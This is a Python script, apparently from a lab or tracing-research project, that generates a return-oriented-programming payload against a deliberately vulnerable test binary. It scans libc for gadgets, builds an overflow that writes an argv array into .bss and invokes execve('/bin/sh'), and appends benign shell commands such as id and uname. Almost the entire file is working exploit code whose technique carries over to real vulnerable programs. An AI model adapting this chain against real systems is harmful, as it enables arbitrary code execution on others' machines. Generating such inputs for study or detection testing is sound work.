#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
make_attack_full.py — 완전한 공격 시연 입력(argv 세팅 포함)  [collect / 안세진]

이슈 #13 4번. 간단 버전(make_attack_demo.py)은 execve("/bin/sh", NULL, NULL)이라
셸이 argv[0] 역참조에서 죽었다(실제 실행 segfault). 완전 버전은 write gadget으로
.bss 에 argv 배열 ["/bin/sh", NULL]을 만들어 execve("/bin/sh", argv, NULL)을
호출한다. 추적 없이 실행하면 셸이 떠서 뒤에 붙인 명령이 실행된다.

체인(모두 rop_vault no-PIE 고정 주소 + seed 고정 libc):
  1. pop rsi; ret        rsi = 0x404070 (.bss, argv 배열 위치)
  2. pop rdi; ret        rdi = 0x404060 ("/bin/sh" 주소)
  3. mov [rsi],rdi; ret   *0x404070 = 0x404060  (argv[0] = "/bin/sh")
     (argv[1]=0 은 .bss 가 이미 0 이라 안 써도 됨)
  4. pop rdi; ret        rdi = 0x404060 ("/bin/sh")
  5. pop rsi; ret        rsi = 0x404070 (argv)
  6. pop rax; ret        rax = 59 (execve)
  7. syscall             execve("/bin/sh", argv, envp)

주의: envp(rdx)는 NULL 을 보장하지 않지만, 대부분 execve 는 동작한다. 실패하면
rdx 를 0 으로 맞추는 gadget 을 추가해야 한다(pop rdx 없음 → xor 등 필요).
실제 피해 명령은 넣지 않는다(echo·id·uname 만).
"""
import argparse
import struct
import sys
from pathlib import Path

try:
    from make_f2_violation import scan_libc, LIBC_BASE, TRUSTED_CMD, VULN_BUF_TO_RET
except ImportError:
    sys.stderr.write("make_f2_violation.py 를 같은 폴더(collect/)에 두세요.\n")
    raise

BSS_ARGV = 0x404070  # .bss, 0 초기화, RW. argv 배열을 여기 만든다.

SHELL_CMDS = (
    b"\n"
    b"echo '=== PWNED BY ROP: shell is running ==='\n"
    b"id\n"
    b"uname -a\n"
    b"echo '=== end of attacker commands ==='\n"
    b"exit\n"
)


def p64(v):
    return struct.pack("<Q", v)


def scan_write_gadget(sysroot_libc, base):
    """mov qword ptr [rsi], rdi ; ret 주소를 찾는다."""
    from elftools.elf.elffile import ELFFile
    pat = b"\x48\x89\x3e\xc3"
    with open(sysroot_libc, "rb") as f:
        for seg in ELFFile(f).iter_segments():
            if seg["p_type"] == "PT_LOAD" and (seg["p_flags"] & 0x1):
                i = seg.data().find(pat)
                if i >= 0:
                    return base + seg["p_vaddr"] + i
    raise RuntimeError("mov [rsi],rdi; ret 를 libc 에서 못 찾음")


def build(addrs):
    c = b"A" * VULN_BUF_TO_RET
    # 1~3: argv[0] = "/bin/sh" 를 .bss 에 쓴다
    c += p64(addrs["pop_rsi"]) + p64(BSS_ARGV)       # rsi = argv 위치
    c += p64(addrs["pop_rdi"]) + p64(TRUSTED_CMD)    # rdi = "/bin/sh"
    c += p64(addrs["write"])                          # *argv = "/bin/sh"
    # 4~7: execve("/bin/sh", argv, envp)
    c += p64(addrs["pop_rdi"]) + p64(TRUSTED_CMD)    # rdi = "/bin/sh"
    c += p64(addrs["pop_rsi"]) + p64(BSS_ARGV)       # rsi = argv
    c += p64(addrs["pop_rax"]) + p64(59)             # rax = execve
    c += p64(addrs["syscall"])                        # syscall
    return c


def main(argv=None):
    ap = argparse.ArgumentParser(description="완전한 공격 시연 입력(argv 세팅)")
    ap.add_argument("--out", default="collect/inputs/attack-full.txt")
    ap.add_argument("--sysroot-libc",
                    default="target/sysroot/lib/x86_64-linux-gnu/libc.so.6")
    ap.add_argument("--libc-base", default=hex(LIBC_BASE))
    ap.add_argument("--no-cmds", action="store_true",
                    help="셸 명령을 붙이지 않음(셸만 띄움)")
    args = ap.parse_args(argv)

    base = int(args.libc_base, 16)
    g = scan_libc(Path(args.sysroot_libc), base)
    addrs = {
        "pop_rdi": g["pop_rdi"], "pop_rsi": g["pop_rsi"],
        "pop_rax": g["pop_rax"], "syscall": g["syscall_site"],
        "write": scan_write_gadget(args.sysroot_libc, base),
    }
    payload = build(addrs)
    data = payload if args.no_cmds else payload + SHELL_CMDS
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(data)

    print(f"[make_attack_full] wrote {out} ({len(data)} bytes)")
    print(f"  write gadget (mov [rsi],rdi; ret): {hex(addrs['write'])}")
    print(f"  argv 배열 위치 (.bss)            : {hex(BSS_ARGV)}")
    print(f"  execve(\"/bin/sh\", argv, envp)")
    print(f"  셸 명령: {'없음(--no-cmds)' if args.no_cmds else 'echo·id·uname'}")
    print("  실행: collect/run_attack.sh attack-full (추적 없이)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
